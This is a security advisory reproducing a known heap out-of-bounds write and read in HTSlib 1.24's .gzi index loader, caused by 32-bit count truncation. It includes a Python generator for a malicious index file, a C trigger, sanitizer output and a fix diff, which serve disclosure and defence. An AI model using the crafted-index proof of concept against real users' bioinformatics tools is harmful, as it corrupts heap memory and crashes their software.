#  — HTSlib 1.24: 32-bit index-count truncation in `bgzf_index_load_hfile()` leads to heap out-of-bounds write and read

**Date:** 2026-12-09
**Target:** HTSlib 1.24 (`bgzf.c`), upstream `samtools/htslib`
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** Publicly disclosed 2026-10-27 as CVE-2026-116742; **unfixed in the 1.24 tree analysed here**. This report is a wire-level reproduction and root-cause analysis, not a new identifier request.

---

## 1. Summary

`bgzf_index_load_hfile()` reads an entry count as `uint64_t` and stores it into a
32-bit `int` field. A crafted `.gzi` index declaring `0xFFFFFFFF` entries
truncates to `noffs == moffs == 0`. The function then writes `offs[0]` into a
`malloc(0)` region (heap out-of-bounds **write**), and a later seek walks
`offs[-1]` (heap out-of-bounds **read**).

Both effects are reproduced deterministically against an ASan-instrumented
build of the 1.24 sources present on the analysis host. A two-line repair
(`int` → `size_t`, plus a sane upper bound) removes both.

---

## 2. Affected component

| Item | Value |
|---|---|
| Product | HTSlib (used by samtools, bcftools, and downstream tools) |
| Version tested | 1.24 (source tree, `VERSION=1.24`) |
| File | `bgzf.c` |
| Functions | `bgzf_index_load_hfile()` (line 2493), `bgzf_useek()` (line 2565) |
| Input | A `.gzi` index file accompanying a BGZF-compressed data file |
| Build | gcc, `-g -O1 -fsanitize=address -fno-omit-frame-pointer` |

---

## 3. Root cause

### 3.1 The 32-bit field — `bgzf.c:172`

```c
struct bgzidx_t
{
    int noffs, moffs;       // the size of the index, n:used, m:allocated
    bgzidx1_t *offs;        // offsets
    uint64_t ublock_addr;
};
```

`noffs` and `moffs` are `int`. Every offset array subscript and the binary
search bound are derived from them.

### 3.2 The truncating assignment — `bgzf.c:2497-2506`

```c
    uint64_t x;
    if (hread_uint64(&x, idx) < 0) goto fail;
    if (x >= ((SIZE_MAX < UINT64_MAX ? SIZE_MAX : UINT64_MAX)
              / sizeof(bgzidx1_t) / 2))
        goto fail;

    fp->idx->noffs = fp->idx->moffs = x + 1;
    fp->idx->offs  = (bgzidx1_t*) malloc(fp->idx->moffs*sizeof(bgzidx1_t));
    if (fp->idx->offs == NULL) goto fail;
    fp->idx->offs[0].caddr = fp->idx->offs[0].uaddr = 0;
```

The guard only rejects values near `SIZE_MAX`. On a 64-bit build `x =
0xFFFFFFFF` passes the guard, `x + 1 = 0x100000000` is assigned to an `int`
and truncates to **0**. As a result:

* `moffs = 0` → `malloc(0 * 16)` returns a minimal 1-byte allocation;
* the very next statement writes `offs[0].caddr` and `offs[0].uaddr`
  (16 bytes) at the start of that 1-byte region — **8-byte write past the end**.

The existing `SIZE_MAX` comparison is a 64-bit guard on a 32-bit field; it
cannot see the truncation.

### 3.3 The negative subscript — `bgzf.c:2601-2613`

```c
    // binary search
    int ilo = 0, ihi = fp->idx->noffs - 1;      /* == -1 when noffs == 0 */
    while ( ilo<=ihi ) { ... }                  /* loop never runs */
    int i = ilo-1;                              /* == -1 */
    off_t offset = 0;
    if (bgzf_seek_common(fp, fp->idx->offs[i].caddr, 0) < 0)   /* offs[-1] */
```

With `noffs == 0`, `ihi` is `-1`, the search loop is skipped, and `i` becomes
`-1`. The read of `offs[-1].caddr` is 8 bytes **before** the allocation.

---

## 4. Reproduction

### 4.1 Crafted index

A `.gzi` file whose first eight bytes are the little-endian count:

```text
ff ff ff ff 00 00 00 00          uint64 count = 0xFFFFFFFF
```

Generator:

```python
import struct
open("evil.gzi", "wb").write(struct.pack("<Q", 0xFFFFFFFF))
```

### 4.2 Driver

```c
BGZF *fp = bgzf_open(argv[1], "r");
int rl = bgzf_index_load(fp, argv[1], ".gzi");
int r  = bgzf_useek(fp, 100, SEEK_SET);
bgzf_close(fp);
```

### 4.3 Observed result — out-of-bounds write

The `offs[0]` store faults before the seek is reached:

```text
==ERROR: AddressSanitizer: heap-buffer-overflow
WRITE of size 8
    #0 bgzf_index_load_hfile   bgzf.c:2506
    #1 bgzf_index_load         bgzf.c:2545
0x... is located 0 bytes after 1-byte region
allocated by malloc -> bgzf_index_load_hfile bgzf.c:2504
```

### 4.4 Observed result — out-of-bounds read

With the `offs[0]` store suppressed in a probe build (to model a release build
where the write may land in allocator slack rather than faulting), the seek
reaches the negative subscript:

```text
==ERROR: AddressSanitizer: heap-buffer-overflow
READ of size 8
    #0 bgzf_useek              bgzf.c:2613
    #1 main
0x... is located 8 bytes before 1-byte region
allocated by malloc -> bgzf_index_load_hfile bgzf.c:2504
```

### 4.5 A/B on the repair

Applying `int` → `size_t` for `noffs`/`moffs`, casting the assignment, and
adding an `INT_MAX` bound:

```diff
-    int noffs, moffs;       // the size of the index, n:used, m:allocated
+    size_t noffs, moffs;    // the size of the index, n:used, m:allocated

-    fp->idx->noffs = fp->idx->moffs = x + 1;
-    fp->idx->offs  = (bgzidx1_t*) malloc(fp->idx->moffs*sizeof(bgzidx1_t));
+    if (x > (uint64_t)INT_MAX) goto fail;
+    fp->idx->noffs = fp->idx->moffs = (size_t)x + 1;
+    fp->idx->offs  = (bgzidx1_t*) calloc(fp->idx->moffs, sizeof(bgzidx1_t));
```

| Build | `bgzf_index_load` | ASan report |
|---|---|---|
| 1.24 unmodified | 0 (success) | **heap-buffer-overflow**, write at 2506 / read at 2613 |
| repaired | -1 (rejected) | none; subsequent `bgzf_useek` returns -1 |

Legitimate indexes (`count = 0`, real files with matching entry data) still
load and seek correctly.

---

## 5. Upstream fix

The 1.25 release commit `18dddf02bb2c0053b32acec427723555a24b2873` makes the
same structural change — `int` to `size_t` — and additionally introduces
`bgzf_index_grow()` so the offset array is grown with `hts_realloc_p()` rather
than sized once from an attacker-supplied count. The fix is back-ported to
1.24.1, 1.23.3, 1.22.4 and 1.21.3.

---

## 6. Attacker model

**Conditions.** The attacker supplies the index file that a user opens together
with a BGZF-compressed data file — for example a downloaded `.bam`/`.vcf.gz`
bundle whose `.gzi`/`.csi` companion is attacker-controlled. No privileges are
required; user interaction (opening the file) is required.

**Proven**

* Deterministic heap out-of-bounds write of 8 bytes at `bgzf.c:2506`.
* Deterministic heap out-of-bounds read of 8 bytes at `bgzf.c:2613`.
* Both are reachable through the public API (`bgzf_open` → `bgzf_index_load`
  → `bgzf_useek`), i.e. through ordinary samtools/bcftools use.

**Explicitly not claimed**

* No control over the written value beyond what lies at `offs[0]`, which is
  fixed to zero; the practical effect is heap metadata/neighbour corruption and
  a crash, not a demonstrated arbitrary write.
* No code execution was demonstrated.
* The read leaks 8 bytes of the allocation header region, not attacker-chosen
  memory.

---

## 7. Deduplication

This is **CVE-2026-116742**, publicly disclosed 2026-10-27 via oss-security and
NVD, with the fix in 1.25 / 1.24.1. The 1.24 tree analysed here predates the
fix. No new identifier is requested; the contribution of this report is the
independent wire-level reproduction of both the write and the read, and the
exact truncation arithmetic.

---

## 8. Impact assessment

| Field | Value |
|---|---|
| Title | HTSlib `bgzf_index_load_hfile()` 32-bit index count truncation |
| CWE | **CWE-197** (Numeric Truncation Error) [primary]; **CWE-787** (Out-of-bounds Write) and **CWE-125** (Out-of-bounds Read) [secondary] |
| CVSS v3.1 | `AV:L/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:L` = **4.4** MEDIUM |
| Rationale | Local file input, low complexity, no privileges, user must open the crafted index, limited integrity/availability impact; no confidentiality gain demonstrated |
| Alignment | NVD/GHSA rate this 4.8 under CVSS v4.0; the v3.1 equivalent is 4.4 |

---

## 9. Scope and limitations

* All work was performed on a single authorised research host against a locally
  built copy of the 1.24 sources. No third-party system was contacted.
* Only 1.24 was executed; the 1.25 fix was reviewed at source level.
* The out-of-bounds read was demonstrated in a probe build with the write
  suppressed; in an unmodified build the write faults first. Both code paths
  are present in the shipped source.
* No exploitation beyond crash / heap-corruption potential was attempted.
